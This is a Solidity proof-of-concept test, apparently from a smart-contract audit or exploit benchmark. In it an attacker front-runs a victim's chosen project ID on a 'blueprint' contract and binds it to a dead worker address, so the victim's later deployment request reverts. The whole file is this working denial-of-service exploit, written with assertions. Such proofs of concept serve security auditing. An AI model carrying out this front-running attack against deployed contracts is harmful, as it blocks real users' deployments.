// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_447_L02_r3 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal victim = address(0xB0B);
    address internal deadWorker = address(0xDEAD);

    function _deployData(bytes32 pid, address worker) internal view returns (bytes memory) {
        return abi.encodeCall(
            blueprint.createProjectIDAndPrivateDeploymentRequest,
            (pid, "proposal", worker, "https://server")
        );
    }

    function exploit() internal override {
        _attacker(attacker);
        _victim(victim);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        bytes32 pidBefore = keccak256("victim-project-before");
        bytes32 pidTarget = keccak256("victim-project-target");

        // Legitimate operation before the attack: victim creates a private deployment request.
        vm.prank(victim);
        bool okBefore = _probe("createPrivateDeployment", address(blueprint), _deployData(pidBefore, workerAddress));
        assertTrue(okBefore, "legit op before should succeed");

        // Attacker front-runs victim's intended projectId, binding it to a dead worker.
        vm.prank(attacker);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pidTarget, "proposal", deadWorker, "https://server"
        );
        (, address deployWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(deployWorker, deadWorker, "request bound to dead worker");

        // Victim's fresh operation for the same projectId now reverts (projectId already exists).
        vm.prank(victim);
        bool okAfter = _probe("createPrivateDeployment", address(blueprint), _deployData(pidTarget, workerAddress));
        assertFalse(okAfter, "victim op should be blocked");
    }
}
